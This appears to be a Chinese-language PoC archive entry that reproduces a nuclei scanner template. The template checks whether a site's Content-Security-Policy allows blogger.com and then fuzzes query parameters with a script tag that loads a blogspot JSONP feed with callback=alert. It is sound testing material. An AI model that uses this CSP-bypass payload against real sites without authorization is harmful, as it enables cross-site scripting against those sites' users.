---
title: 'yugiohmonstrosdeduelo-blogger-csp-bypass: Content-Security-Policy Bypass - Yugiohmonstrosdeduelo Blogger'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Yugiohmonstrosdeduelo Blogger
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yugiohmonstrosdeduelo-blogger-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/ifP_oVDKePoYZuNjfI5lUUtI7EAvnRrnh7fRs0eJlT84GCXLiO4AjJoJh3YmjDsF2ztNg9Nz4Zxw2tj-ruw3sXEqPugNzyh3mJ5p6Fi3hgAUh6bHcUdfvyfnXExpyQpYZL5GhHg4SQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/ACK-J/CSP-B-Gone/blob/main/data.tsv
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/projectdiscovery/nuclei-templates
---

# yugiohmonstrosdeduelo-blogger-csp-bypass: Content-Security-Policy Bypass - Yugiohmonstrosdeduelo Blogger

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ifP_oVDKePoYZuNjfI5lUUtI7EAvnRrnh7fRs0eJlT84GCXLiO4AjJoJh3YmjDsF2ztNg9Nz4Zxw2tj-ruw3sXEqPugNzyh3mJ5p6Fi3hgAUh6bHcUdfvyfnXExpyQpYZL5GhHg4SQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Yugiohmonstrosdeduelo Blogger
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yugiohmonstrosdeduelo-blogger-csp-bypass

info:
  name: Content-Security-Policy Bypass - Yugiohmonstrosdeduelo Blogger
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yugiohmonstrosdeduelo-blogger,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "blogger.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yugiohmonstrosdeduelo_blogger_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://yugiohmonstrosdeduelo.blogspot.com/feeds/posts/summary?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yugiohmonstrosdeduelo_blogger_csp_xss == true"
# digest: 490a0046304402207267a3bde8919b9eb8b0ba95b38c965d346b3438130b62cbe499da48b1b4618d02204145fbbea7f62e41be54f438f528d8b27c628696d179887eac40c0b8a55fa91e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yugiohmonstrosdeduelo-blogger-csp-bypass-content-security-policy-bypass-yugiohmonstrosdedu.yaml`](../../pocs/2025/2025_yugiohmonstrosdeduelo-blogger-csp-bypass-content-security-policy-bypass-yugiohmonstrosdedu.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yugiohmonstrosdeduelo-blogger-csp-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/ACK-J/CSP-B-Gone/blob/main/data.tsv
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/projectdiscovery/nuclei-templates
